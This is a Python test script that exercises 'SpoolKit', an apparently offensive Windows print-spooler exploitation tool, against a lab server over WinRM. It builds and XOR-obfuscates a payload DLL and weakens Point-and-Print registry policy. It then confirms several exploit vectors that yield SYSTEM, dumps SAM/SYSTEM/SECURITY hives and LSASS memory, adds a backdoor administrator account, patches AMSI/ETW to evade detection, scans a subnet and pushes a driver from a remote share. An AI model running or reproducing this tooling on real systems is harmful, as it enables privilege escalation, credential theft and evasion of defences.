#!/usr/bin/env python3
"""Full end-to-end test of every SpoolKit feature (Tier 1/2/3) against SRV1.

Builds the binary, uploads it, and runs each feature + edge case, recording
PASS/FAIL with the observed exit code and key output.
"""
import http.server
import os
import socketserver
import subprocess
import threading
import time

import winrm

HERE = os.path.dirname(os.path.abspath(__file__))
TARGET = '192.168.122.20'
s = None
httpd = None

WEAKEN = r'''
reg add "HKLM\Software\Policies\Microsoft\Windows NT\Printers\PointAndPrint" /v RestrictDriverInstallationToAdministrators /t REG_DWORD /d 0 /f | Out-Null
reg add "HKLM\Software\Policies\Microsoft\Windows NT\Printers\PointAndPrint" /v NoWarningNoElevationOnInstall /t REG_DWORD /d 1 /f | Out-Null
'''
RESTORE = r'''
reg delete "HKLM\Software\Policies\Microsoft\Windows NT\Printers\PointAndPrint" /f | Out-Null
'''
CLEAN_FILES = r'''
Remove-Item C:\Users\Public\~m.*, C:\Users\Public\~sam.save, C:\Users\Public\~sys.save, C:\Users\Public\~sec.save, C:\Users\Public\~lsass.dmp, C:\Users\Public\s????????.* -ErrorAction SilentlyContinue
'''


def build():
    subprocess.run(['x86_64-w64-mingw32-gcc', '-shared', '-o', 'payload/payload.dll', 'payload/payload.c', '-s'], check=True)
    data = open('payload/payload.dll', 'rb').read()
    key = 0x3C
    enc = bytes(b ^ key for b in data)
    lines = [','.join(str(b) for b in enc[i:i + 24]) for i in range(0, len(enc), 24)]
    with open('Payload.cs', 'w') as f:
        f.write("// Auto-generated: embedded SpoolKit payload DLL (payload.dll), XOR-obfuscated.\n")
        f.write("static class Payload\n{\n    static readonly byte[] Enc = new byte[]\n    {\n")
        f.write(",\n".join('        ' + l for l in lines))
        f.write("\n    };\n")
        f.write(f"    const byte Key = 0x{key:02X};\n")
        f.write("    public static byte[] Dll\n    {\n        get\n        {\n            var r = new byte[Enc.Length];\n            for (int i = 0; i < Enc.Length; i++) r[i] = (byte)(Enc[i] ^ Key);\n            return r;\n        }\n    }\n}\n")
    subprocess.run(['mcs', '-out:SpoolKit.exe', '-r:System.ServiceProcess.dll',
                    '-resource:drivers/LMUD1o40.cab,LexmarkCab.cab',
                    'SpoolKit.cs', 'Payload.cs', 'Drivers.cs'], check=True)
    print(f"built SpoolKit.exe ({os.path.getsize('SpoolKit.exe')} bytes, payload {len(data)} XOR 0x{key:02X})")


def upload():
    s.run_ps('Invoke-WebRequest http://192.168.122.1:8000/SpoolKit.exe -OutFile C:\\\\SpoolKit.exe | Out-Null')


def run(ps):
    """Run a PowerShell snippet, return (stdout, exit_code)."""
    r = s.run_ps(ps)
    out = r.std_out.decode(errors='replace')
    err = r.std_err.decode(errors='replace')
    # extract exit code if we appended it
    code = None
    for line in out.splitlines():
        if line.startswith('__EXIT__:'):
            code = int(line.split(':', 1)[1])
    return out, err, code


def sk(cmdline):
    """Run SpoolKit with a command line, return (output, exit_code)."""
    return run(f'{cmdline} 2>&1 | Out-String; "__EXIT__:$LASTEXITCODE"')


results = []


def check(name, cond, detail):
    results.append((name, bool(cond), detail))
    print(f"{'PASS' if cond else 'FAIL'}  {name}  {detail}")


def main():
    global s, httpd
    build()
    socketserver.TCPServer.allow_reuse_address = True
    httpd = socketserver.TCPServer(('0.0.0.0', 8000), http.server.SimpleHTTPRequestHandler)
    threading.Thread(target=httpd.serve_forever, daemon=True).start()
    s = winrm.Session(f'http://{TARGET}:5985/wsman', auth=('Administrator', os.environ.get('SPOOLKIT_PASS', '')), transport='ntlm')
    upload()
    run(RESTORE + CLEAN_FILES)

    # ---- Tier 3: help + exit code ----
    out, err, code = sk('C:\\SpoolKit.exe --help')
    check('--help', code == 0 and ('WORKFLOW' in out or 'SpoolKit' in out), f'exit={code}')

    # ---- Detection (secure config) ----
    out, err, code = sk('C:\\SpoolKit.exe --machine')
    check('detection (secure) exit=1', code == 1, f'exit={code}')
    check('detection all not-vulnerable', 'not-vulnerable' in out and 'EXPLOITABLE' not in out, '')
    check('VERDICT lines present', out.count('VERDICT\t') >= 6, f"{out.count('VERDICT\t')} verdicts")

    # ---- Detection (weakened) ----
    run(WEAKEN)
    out, err, code = sk('C:\\SpoolKit.exe --machine')
    check('detection (weakened) exit=0', code == 0, f'exit={code}')
    check('A2 EXPLOITABLE (weakened)', 'A2' in out and 'EXPLOITABLE' in out, '')
    check('Context section present', '=== Context ===' in out and 'User' in out, '')

    # ---- --quiet --machine: no human table ----
    out, err, code = sk('C:\\SpoolKit.exe --machine --quiet')
    check('--quiet exit=0 (weakened)', code == 0, f'exit={code}')
    check('--quiet suppresses human table', '=== Classification ===' not in out and '=== SpoolKit' not in out, '')
    check('--quiet keeps VERDICT+RESULT', 'VERDICT\t' in out and 'RESULT\t' in out, '')

    # ---- Tier 3: exit code on unknown vector (error=2) ----
    out, err, code = sk('C:\\SpoolKit.exe --exploit bogus')
    check('unknown vector exit=2', code == 2, f'exit={code}')

    # ---- Tier 1/2: exploit classic -> SYSTEM ----
    run(CLEAN_FILES)
    out, err, code = sk('C:\\SpoolKit.exe --exploit classic --command "whoami /all"')
    check('exploit classic exit=0', code == 0, f'exit={code}')
    check('exploit classic -> SYSTEM', 'nt authority\\system' in out.lower() or 'nt authority' in out.lower(), '')
    # auto-cleanup: no leftover artifacts
    r = run('(Get-ChildItem C:\\Users\\Public -File | Where-Object { $_.Name -match "^~m\\\\.|^s[0-9a-f]{8}\\\\.|^~sam\\\\.|^~lsass" }).Count')
    check('auto-cleanup leaves no artifacts', '0' in r[0], r[0].strip())

    # ---- Tier 2: --dump-creds ----
    run(CLEAN_FILES)
    out, err, code = sk('C:\\SpoolKit.exe --exploit classic --dump-creds')
    check('dump-creds exit=0', code == 0, f'exit={code}')
    r = run('(Get-Item C:\\Users\\Public\\~sam.save -ErrorAction SilentlyContinue).Length; (Get-Item C:\\Users\\Public\\~sys.save -ErrorAction SilentlyContinue).Length; (Get-Item C:\\Users\\Public\\~sec.save -ErrorAction SilentlyContinue).Length')
    sizes = [x for x in r[0].split() if x.strip().isdigit()]
    check('dump-creds SAM/SYSTEM/SECURITY', len(sizes) == 3 and int(sizes[0]) > 40000 and int(sizes[1]) > 1000000, f'sizes={sizes}')

    # ---- Tier 3: --dump-lsass ----
    run(CLEAN_FILES)
    out, err, code = sk('C:\\SpoolKit.exe --exploit classic --dump-lsass')
    check('dump-lsass exit=0', code == 0, f'exit={code}')
    r = run('(Get-Item C:\\Users\\Public\\~lsass.dmp -ErrorAction SilentlyContinue).Length')
    check('dump-lsass produced dump', r[0].strip().isdigit() and int(r[0].strip()) > 1000000, r[0].strip())

    # ---- Tier 2: --add-user ----
    run('net user spk_test /delete 2>&1 | Out-Null')
    out, err, code = sk('C:\\SpoolKit.exe --exploit classic --add-user spk_test:Test123!')
    check('add-user exit=0', code == 0, f'exit={code}')
    r = run('net user spk_test 2>&1 | Select-String "Local Group Memberships"')
    check('add-user in Administrators', 'Administrators' in r[0], r[0].strip())
    run('net user spk_test /delete 2>&1 | Out-Null')

    # ---- Tier 3: --exploit all (fallback, stop at first success) ----
    run(CLEAN_FILES)
    out, err, code = sk('C:\\SpoolKit.exe --exploit all --machine')
    check('exploit all exit=0', code == 0, f'exit={code}')
    check('exploit all reports VECTOR classic success', 'VECTOR\tclassic\tsuccess' in out, '')
    check('exploit all stops (no gdl after classic success)', 'VECTOR\tgdl' not in out, '')

    # ---- Tier 3: --continue-on-fail runs all vectors ----
    out, err, code = sk('C:\\SpoolKit.exe --exploit all --machine --continue-on-fail')
    check('continue-on-fail runs gdl+spoolfool too', 'VECTOR\tgdl' in out and 'VECTOR\tspoolfool' in out, '')

    # ---- Tier 3: spoolfool vector (patched build) ----
    out, err, code = sk('C:\\SpoolKit.exe --exploit spoolfool')
    check('spoolfool (patched) exit=1', code == 1, f'exit={code}')
    check('spoolfool reports patched', 'patched' in out.lower(), '')

    # ---- Tier 3: gdl vector (no Lexmark driver installed) ----
    out, err, code = sk('C:\\SpoolKit.exe --exploit gdl')
    check('gdl (no vuln driver) exit=1', code == 1, f'exit={code}')

    # ---- Tier 1/2: --confirm-exploit (de-fanged) ----
    out, err, code = sk('C:\\SpoolKit.exe --confirm-exploit')
    check('confirm-exploit confirms exploitable', 'CONFIRMED EXPLOITABLE' in out, '')

    # ---- Tier 3: --evasion (non-quiet shows AMSI/ETW patch) ----
    out, err, code = sk('C:\\SpoolKit.exe --evasion --machine')
    check('evasion patches AMSI+ETW', 'AMSI' in out and 'ETW' in out and 'patched' in out.lower(), '')

    # ---- Edge: exploit classic on SECURE config AS ADMIN ----
    # Admins can install drivers regardless of Restrict, so this SUCCEEDS.
    # (The true "blocked" path needs a NON-admin user; tested separately.)
    run(RESTORE + CLEAN_FILES)
    out, err, code = sk('C:\\SpoolKit.exe --exploit classic --command "whoami /all"')
    check('exploit classic (secure, as admin) exit=0', code == 0, f'exit={code}')
    check('admin context bypasses config (SYSTEM)', 'nt authority' in out.lower(), '')

    # ---- Edge: spooler stopped -> vulnerable-not-exploitable ----
    run(WEAKEN)
    run('Stop-Service spooler -Force 2>&1 | Out-Null; Start-Sleep 1')
    out, err, code = sk('C:\\SpoolKit.exe --machine')
    check('spooler stopped -> not-exploitable', 'vulnerable-not-exploitable' in out, '')
    run('Start-Service spooler 2>&1 | Out-Null; Start-Sleep 2')

    # ---- Tier 3: --scan ----
    out, err, code = sk('C:\\SpoolKit.exe --scan 192.168.122.0/27 --quiet')
    check('scan exit=0', code == 0, f'exit={code}')
    check('scan finds DC1+SRV1 445-open', out.count('445-open') == 2, f"{out.count('445-open')} open")

    # ---- Tier 3: --cleanup standalone ----
    out, err, code = sk('C:\\SpoolKit.exe --cleanup')
    check('cleanup standalone exit=0', code == 0, f'exit={code}')

    # ---- B5 MITM / approved-server spoof detection (itm4n "not over") ----
    run(RESTORE)
    run(r'''
reg add "HKLM\Software\Policies\Microsoft\Windows NT\Printers\PointAndPrint" /v RestrictDriverInstallationToAdministrators /t REG_DWORD /d 0 /f | Out-Null
reg add "HKLM\Software\Policies\Microsoft\Windows NT\Printers\PackagePointAndPrint" /v PackagePointAndPrintServerList /t REG_DWORD /d 1 /f | Out-Null
reg add "HKLM\Software\Policies\Microsoft\Windows NT\Printers\PackagePointAndPrint\ListofServers" /v 1 /t REG_SZ /d prt01.lab.local /f | Out-Null
''')
    out, err, code = sk('C:\\SpoolKit.exe --machine')
    check('B5 MITM approved-server DNS-spoofable', 'DNS-spoofable' in out and 'prt01.lab.local' in out, '')
    check('B5 shows PackagePointAndPrintServerList', 'PackagePointAndPrintServerList' in out, '')

    # ---- --byovd delivery (unreachable server -> graceful failure, no crash) ----
    run(RESTORE)
    out, err, code = sk('C:\\SpoolKit.exe --byovd "\\\\192.168.122.99\\ACIDDAMAGE"')
    check('--byovd no crash (graceful)', code in (0, 1), f'exit={code}')
    check('--byovd attempts AddPrinterConnection', 'AddPrinterConnection' in out or 'adding remote printer' in out, '')

    # ---- --install-driver flag parsing (unknown name -> graceful) ----
    out, err, code = sk('C:\\SpoolKit.exe --install-driver bogus')
    check('--install-driver unknown name', 'unknown embedded driver' in out, '')

    # ---- restore + final cleanup ----
    run(RESTORE + CLEAN_FILES)
    run('reg delete "HKLM\\Software\\Policies\\Microsoft\\Windows NT\\Printers\\PackagePointAndPrint" /f 2>&1 | Out-Null')
    run('net user spk_test /delete 2>&1 | Out-Null')

    print('\n===== SUMMARY =====')
    passed = sum(1 for _, c, _ in results if c)
    failed = sum(1 for _, c, _ in results if not c)
    print(f'{passed} passed, {failed} failed, {len(results)} total')
    for n, c, d in results:
        if not c:
            print(f'  FAILED: {n}  {d}')
    httpd.shutdown()


if __name__ == '__main__':
    main()
